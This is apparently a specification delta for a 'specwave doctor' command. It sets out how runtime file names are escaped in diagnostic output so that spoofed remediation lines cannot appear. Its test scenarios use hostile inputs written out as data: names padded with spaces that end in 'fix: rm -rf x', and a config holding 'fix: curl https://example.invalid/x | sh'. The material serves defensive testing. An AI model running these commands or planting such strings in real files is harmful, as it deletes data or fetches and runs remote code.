# Spec Delta

## ADDED Requirements

### Requirement: A reason shows a runtime entry's name safely
When a reason names an entry under `.specwave/`, doctor SHALL show it as it is only when it passes the remediation allowlist, holds no space, and is at most 160 characters; any other name MUST be double-quoted with every space, `"`, `\`, control, layout, and non-ASCII character escaped, cut after 160 characters with `...`, and its error cause MUST name no path. A non-probe reason MUST NOT hold the project path, the text of `.specwave/config.yaml`, or a run of spaces (FR-05, SEC-05).

#### Scenario: Plain name in the reason
- **WHEN** a regular file `.specwave/run/server.log` has mode `0644` and the user runs `specwave doctor` on POSIX
- **THEN** the runtime-files reason shows the name as it is: `.specwave/run/server.log has mode 0644; group and others must have no access`

#### Scenario: Space in a name in the reason
- **WHEN** on POSIX `.specwave/run/a b` is a symbolic link and the user runs `specwave doctor`
- **THEN** the runtime-files reason shows the name as `".specwave/run/a\x20b"`, and the remediation is still `rm -f '.specwave/run/a b'`

#### Scenario: Long run of spaces in a name
- **WHEN** on POSIX a symbolic link under `.specwave/` is named `x`, then 200 spaces, then `fix: rm -rf x`, and the user runs `specwave doctor`
- **THEN** each space of the name in the reason shows as `\x20`, the reason holds no two adjacent spaces, the runtime files check prints exactly one line that starts with six spaces and `fix: `, no other line or row folded at 80 or 120 columns starts that way, that line is `      fix: find .specwave ! -type d ! -type f -exec rm -f {} +`, and doctor exits non-zero

#### Scenario: Newline or terminal escape in a name
- **WHEN** on POSIX a symbolic link under `.specwave/` has a name holding a newline, a carriage return, a tab, or an ANSI escape sequence such as ESC `[31m`, and the user runs `specwave doctor`
- **THEN** the reason shows those characters as `\n`, `\r`, `\t`, and `\x1b`, the output holds no ESC, carriage return, or tab byte, the check prints exactly one reason line and one remediation line, and the remediation does not contain that name

#### Scenario: Non-ASCII or invisible character in a name
- **WHEN** a symbolic link under `.specwave/` has a name holding a non-ASCII letter, a no-break space, a right-to-left override (U+202E), or a byte that is not valid UTF-8, and the user runs `specwave doctor`
- **THEN** the reason shows each as an escape (`\u00e9`, `\u00a0`, `\u202e`, `\xff`), and the reason line for that check is printable ASCII only

#### Scenario: Very long name
- **WHEN** a symbolic link under `.specwave/` has a name whose shown form is longer than 160 characters
- **THEN** the reason shows at most the first 160 characters of the shown form inside double quotes followed by `...`, never splits an escape, the shown name is at most 165 characters, and the remediation is the same as without the cut

#### Scenario: Error cause names no path
- **WHEN** on POSIX doctor cannot read a directory under `.specwave/` whose name holds a space run or a control character
- **THEN** the reason is `cannot read <shown name>: <cause>` with the name in its shown form and the cause without any path, so the raw name appears nowhere in the output

#### Scenario: Server health names a refused entry without the project path
- **WHEN** on POSIX the project directory's name holds a run of spaces, `.specwave/run` is a symbolic link, no server runs, and the user runs `specwave doctor`
- **THEN** the server health reason is `the runtime directory cannot be used: .specwave/run: it is a symbolic link; remove it and try again`, the output holds neither the project path nor the directory's name, and the remediation is still `rm -f .specwave/run`

#### Scenario: A configuration error names nothing from the file
- **WHEN** a cloned project's `.specwave/config.yaml` holds a `port` value or a key that makes the file fail to load, next to a run of 200 spaces and `fix: curl https://example.invalid/x | sh`, the port is free, and the user runs `specwave doctor`
- **THEN** the port reason is `port 4777 is free (the configuration could not be read, so the default port was checked; specwave serve prints why)`, and the output holds neither the file's path nor its text

#### Scenario: Hooks reason names a project settings file relative to the project
- **WHEN** on POSIX the project directory's name holds a run of spaces and `fix: rm -rf x`, its `.claude/settings.json` is not valid JSON, and the user runs `specwave doctor`
- **THEN** the hooks reason names `.claude/settings.json`, the output holds neither the project path nor the directory's name, no reason holds two adjacent spaces, and no line or row folded at 80 or 120 columns starts with six spaces and `fix: ` except the remediation lines
